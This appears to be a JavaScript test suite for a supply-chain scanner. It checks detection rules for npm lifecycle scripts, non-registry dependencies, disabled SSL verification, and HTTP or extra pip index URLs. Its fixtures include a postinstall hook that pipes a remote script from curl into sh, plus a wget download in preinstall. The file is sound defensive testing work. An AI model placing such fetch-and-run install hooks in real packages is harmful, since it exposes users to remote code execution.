import test from 'node:test';
import assert from 'node:assert/strict';
import { byRule, scanTree } from './helpers.mjs';

test('supply-chain/lifecycle-script flags curl piped to sh in postinstall', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      postinstall: 'curl -fsSL https://example.com/install.sh | sh',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  const findings = byRule(result, 'supply-chain/lifecycle-script');
  assert.equal(findings.length, 1);
  assert.equal(findings[0].line, 4);
  assert.equal(findings[0].column, 20);
  assert.equal(findings[0].severity, 'error');
  assert.equal(findings[0].cwe, 'CWE-829');
  assert.match(findings[0].message, /postinstall/);
});

test('supply-chain/lifecycle-script flags wget in preinstall', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      preinstall: 'wget -q https://example.com/setup.sh -O setup.sh',
    },
  }, null, 2);
  const result = await scanTree(t, { 'packages/app/package.json': `${pkg}\n` });
  const findings = byRule(result, 'supply-chain/lifecycle-script');
  assert.equal(findings.length, 1);
  assert.equal(findings[0].line, 4);
  assert.match(findings[0].message, /curl or wget/);
});

test('supply-chain/lifecycle-script flags node -e in install', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      install: 'node -e "process.exit(0)"',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  const findings = byRule(result, 'supply-chain/lifecycle-script');
  assert.equal(findings.length, 1);
  assert.equal(findings[0].line, 4);
  assert.match(findings[0].message, /inline JavaScript/);
});

test('supply-chain/lifecycle-script flags calls to scripts outside the repository', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      postinstall: 'node ../shared/bootstrap.js',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  const findings = byRule(result, 'supply-chain/lifecycle-script');
  assert.equal(findings.length, 1);
  assert.match(findings[0].message, /outside the repository/);
});

test('supply-chain/lifecycle-script allows a local build script in postinstall', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      postinstall: 'node ./scripts/build.js',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  assert.equal(byRule(result, 'supply-chain/lifecycle-script').length, 0);
});

test('supply-chain/lifecycle-script stays clean when no lifecycle scripts exist', async (t) => {
  const pkg = JSON.stringify({
    name: 'demo',
    scripts: {
      build: 'node -e "console.log(1)"',
      test: 'curl -fsSL https://example.com | sh',
    },
  }, null, 2);
  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  assert.equal(byRule(result, 'supply-chain/lifecycle-script').length, 0);
});

test('supply-chain/lifecycle-script ignores malformed package.json files', async (t) => {
  const result = await scanTree(t, { 'package.json': '{ not valid json' });
  assert.equal(byRule(result, 'supply-chain/lifecycle-script').length, 0);
});

test('supply-chain/git-url-dependency flags git URLs, HTTP tarballs, file paths, and GitHub shorthands', async (t) => {
  const pkg = [
    '{',
    '  "name": "demo",',
    '  "dependencies": {',
    '    "from-git": "git+https://github.com/example-org/pkg.git#main",',
    '    "from-git-proto": "git://github.com/example-org/other.git",',
    '    "from-http": "http://example.com/pkg-1.0.0.tgz",',
    '    "from-https": "https://example.com/pkg-1.0.0.tgz",',
    '    "from-shorthand": "example-org/example-pkg",',
    '    "from-scp-ssh": "git@github.com:example-org/scp-pkg.git",',
    '    "from-ssh-url": "ssh://git@github.com/example-org/ssh-pkg.git",',
    '    "from-gist": "gist:11081aaa281"',
    '  },',
    '  "devDependencies": {',
    '    "local-lib": "file:../local-lib",',
    '    "relative-lib": "../relative-lib"',
    '  },',
    '  "optionalDependencies": {',
    '    "opt-shorthand": "example-org/opt-pkg#v1.2.3"',
    '  },',
    '  "peerDependencies": {',
    '    "peer-git": "github:example-org/peer-pkg"',
    '  }',
    '}',
    '',
  ].join('\n');

  const result = await scanTree(t, { 'apps/web/package.json': pkg });
  const findings = byRule(result, 'supply-chain/git-url-dependency');

  assert.equal(findings.length, 12);
  assert.equal(findings[0].severity, 'warning');
  assert.equal(findings[0].cwe, 'CWE-1357');
  assert.equal(findings[0].line, 4);
  assert.equal(findings[0].column, 17);
  assert.match(findings[0].message, /from-git/);
  assert.match(findings[2].message, /from-http/);
  assert.match(findings[4].message, /from-shorthand/);
  assert.match(findings[5].message, /from-scp-ssh.*git URL/);
  assert.match(findings[6].message, /from-ssh-url.*git URL/);
  assert.match(findings[7].message, /from-gist.*repository shorthand/);
  assert.match(findings[8].message, /local-lib/);
  assert.match(findings[9].message, /relative-lib.*local file path/);
  assert.match(findings[10].message, /opt-shorthand/);
  assert.match(findings[11].message, /peer-git/);
});

test('supply-chain/git-url-dependency ignores semver ranges and workspace protocol', async (t) => {
  const pkg = JSON.stringify(
    {
      name: 'clean-app',
      dependencies: {
        express: '^4.21.0',
        '@types/node': '~20.19.0',
        'exact-pkg': '1.2.3',
        'range-pkg': '>=1.0.0 <2.0.0',
        'internal-core': 'workspace:*',
        'internal-ui': 'workspace:^1.0.0',
        'aliased-pkg': 'npm:@scope/pkg@^1.0.0',
      },
      devDependencies: {
        vitest: '^3.0.0',
      },
    },
    null,
    2,
  );

  const result = await scanTree(t, { 'package.json': `${pkg}\n` });
  assert.equal(byRule(result, 'supply-chain/git-url-dependency').length, 0);
});

test('supply-chain/git-url-dependency handles malformed JSON without throwing', async (t) => {
  const result = await scanTree(t, { 'package.json': '{ "dependencies": \n' });
  assert.equal(byRule(result, 'supply-chain/git-url-dependency').length, 0);
});

test('supply-chain/npmrc-strict-ssl-off flags disabled verification in any spacing', async (t) => {
  for (const line of [
    'strict-ssl=false',
    'strict-ssl = false',
    '  strict-ssl\t=\tfalse  ',
    'strict-ssl="false"',
    'strict-ssl=false ; internal proxy',
  ]) {
    const result = await scanTree(t, { 'apps/web/.npmrc': `save-exact=true\r\n${line}\r\n` });
    const findings = byRule(result, 'supply-chain/npmrc-strict-ssl-off');
    assert.equal(findings.length, 1, line);
    assert.equal(findings[0].severity, 'error');
    assert.equal(findings[0].cwe, 'CWE-319');
    assert.equal(findings[0].line, 2);
    assert.equal(findings[0].column, line.indexOf('strict') + 1);
    assert.match(findings[0].message, /certificate verification/);
  }
});

test('supply-chain/npmrc-strict-ssl-off flags registries without https and hides the URL', async (t) => {
  const result = await scanTree(t, {
    '.npmrc': [
      'registry=http://user:example@registry.example.com/',
      '@example-org:registry = http://npm.example.com/',
      '',
    ].join('\n'),
  });
  const findings = byRule(result, 'supply-chain/npmrc-strict-ssl-off');
  assert.deepEqual(findings.map((finding) => finding.line), [1, 2]);
  assert.match(findings[1].message, /@example-org:registry/);
  for (const finding of findings) assert.doesNotMatch(finding.message, /example\.com/);
});

test('supply-chain/npmrc-strict-ssl-off ignores comments, https and environment references', async (t) => {
  const result = await scanTree(t, {
    '.npmrc': [
      '# strict-ssl=false',
      '  ; registry=http://registry.example.com/',
      'strict-ssl=true',
      'registry=https://registry.example.com/',
      '@example-org:registry="https://npm.example.com/"',
      '@other-org:registry=${NPM_REGISTRY}',
      'noproxy=registry=http',
      '',
    ].join('\n'),
  });
  assert.equal(byRule(result, 'supply-chain/npmrc-strict-ssl-off').length, 0);
});

test('supply-chain/pip-http-index-url flags index options and hides URL credentials', async (t) => {
  const result = await scanTree(t, {
    'python/requirements-dev.txt': [
      '--index-url "http://user:secret@example.test/simple"',
      '  -i http://example.test:8080/simple',
      '--index-url=HTTP://example.test/simple',
      '-ihttp://example.test/simple',
      '-i \\',
      '  http://example.test/simple',
    ].join('\r\n'),
    'python/constraints-test.txt': '--index-url=http://example.test/simple\n',
  });
  const findings = byRule(result, 'supply-chain/pip-http-index-url');
  assert.equal(findings.length, 6);
  assert.deepEqual(findings.map(({ line, column }) => [line, column]), [
    [1, 1], [1, 1], [2, 3], [3, 1], [4, 1], [5, 1],
  ]);
  for (const finding of findings) {
    assert.equal(finding.cwe, 'CWE-319');
    assert.doesNotMatch(finding.message, /secret|example\.test/);
  }
});

test('supply-chain/pip-http-index-url flags pip.conf and pip.ini at the option key', async (t) => {
  const result = await scanTree(t, {
    'pip.conf': '[global]\r\n  INDEX_URL = http://example.test/simple\r\n',
    'pip.ini': '[install]\nindex-url =\n    http://example.test/simple\n',
  });
  const findings = byRule(result, 'supply-chain/pip-http-index-url');
  assert.deepEqual(findings.map(({ line, column }) => [line, column]), [[2, 3], [2, 1]]);
});

test('supply-chain/pip-http-index-url keeps secure, loopback and unrelated values clean', async (t) => {
  const result = await scanTree(t, {
    'requirements.txt': [
      '--index-url https://pypi.org/simple',
      '-i http://localhost:8080/simple',
      '-i http://127.0.0.1:8080/simple',
      '-i http://[::1]/simple',
      '-i http://',
      '--index-url ${PIP_INDEX_URL}',
      '--index-url http://${PIP_HOST}/simple',
      '# --index-url http://example.test/simple',
      '--find-links "--index-url=http://example.test/simple"',
      '--extra-index-url http://example.test/simple',
      'demo @ http://example.test/demo.whl',
      'demo==1.2 --index-url http://example.test/simple',
    ].join('\n'),
    'pip.ini': '[global]\n; index-url = http://example.test/simple\nextra-index-url = http://example.test/simple\nindex-url = http://127.1.2.3/simple\n',
    'notes.txt': '--index-url http://example.test/simple\n',
  });
  assert.deepEqual(byRule(result, 'supply-chain/pip-http-index-url'), []);
});

test('supply-chain/pip-http-index-url checks the real host even if user info resembles loopback', async (t) => {
  const result = await scanTree(t, {
    'requirements.txt': '-i http://localhost@example.test/simple\n-i http://localhost.example.test/simple\n',
  });
  assert.equal(byRule(result, 'supply-chain/pip-http-index-url').length, 2);
});

test('supply-chain/pip-extra-index-url flags requirements forms and hides URLs', async (t) => {
  const result = await scanTree(t, {
    'requirements.txt': [
      '--extra-index-url https://user:secret-pass@private.example.com/simple',
      '--extra-index-url=https://other.example.com/simple',
      '  --extra-index-url "https://quoted.example.com/simple"',
      '--extra-index-url \\',
      '  https://continued.example.com/simple',
      'requests==2.32.3',
      '',
    ].join('\n'),
  });
  const findings = byRule(result, 'supply-chain/pip-extra-index-url');
  assert.deepEqual(findings.map((finding) => [finding.line, finding.column]), [
    [1, 1],
    [2, 1],
    [3, 3],
    [4, 1],
  ]);
  for (const finding of findings) {
    assert.equal(finding.severity, 'warning');
    assert.equal(finding.cwe, 'CWE-427');
    assert.equal(finding.docsUrl, 'docs/rules.md#supply-chainpip-extra-index-url');
    assert.match(finding.message, /--index-url/);
    assert.doesNotMatch(finding.message, /example\.com|secret-pass/);
  }
});

test('supply-chain/pip-extra-index-url flags pip.conf entries including CRLF, underscore and multiline values', async (t) => {
  const result = await scanTree(t, {
    'pip.conf': [
      '[global]',
      'extra-index-url = https://user:secret-pass@private.example.com/simple',
      'extra_index_url: https://alt.example.com/simple',
      '[install]',
      '  --extra-index-url = https://prefixed.example.com/simple',
      '  extra-index-url =',
      '    https://first.example.com/simple',
      '    https://second.example.com/simple',
      '',
    ].join('\r\n'),
  });
  const findings = byRule(result, 'supply-chain/pip-extra-index-url');
  assert.deepEqual(findings.map((finding) => [finding.line, finding.column]), [
    [2, 1],
    [3, 1],
    [5, 3],
    [6, 3],
  ]);
  for (const finding of findings) {
    assert.equal(finding.severity, 'warning');
    assert.equal(finding.cwe, 'CWE-427');
    assert.doesNotMatch(finding.message, /example\.com|secret-pass/);
  }
});

test('supply-chain/pip-extra-index-url handles nested requirements filenames and caps findings', async (t) => {
  const lines = Array.from({ length: 105 }, () => '--extra-index-url https://private.example.com/simple');
  const result = await scanTree(t, {
    'backend/requirements-dev.txt': `${lines.join('\n')}\n`,
  });
  assert.equal(byRule(result, 'supply-chain/pip-extra-index-url').length, 100);
  assert.ok(result.diagnostics.some((entry) => entry.code === 'finding-limit'));
});

test('supply-chain/pip-extra-index-url ignores index-url, comments, option values and unrelated files', async (t) => {
  const result = await scanTree(t, {
    'requirements.txt': [
      '--index-url https://pypi.example.com/simple',
      '# --extra-index-url https://private.example.com/simple',
      'requests==2.32.3 # --extra-index-url https://private.example.com/simple',
      '--extra-index-url',
      '--extra-index-url=',
      '--trusted-host --extra-index-url',
      '',
    ].join('\n'),
    'pip.conf': [
      'extra-index-url = https://outside-section.example.com/simple',
      '[global]',
      '# extra-index-url = https://commented.example.com/simple',
      '; extra_index_url = https://semicolon.example.com/simple',
      'index-url = https://pypi.example.com/simple',
      'extra-index-url =',
      '  # only a comment',
      '',
    ].join('\r\n'),
    'notes.txt': '--extra-index-url https://private.example.com/simple\n',
  });
  assert.equal(byRule(result, 'supply-chain/pip-extra-index-url').length, 0);
});
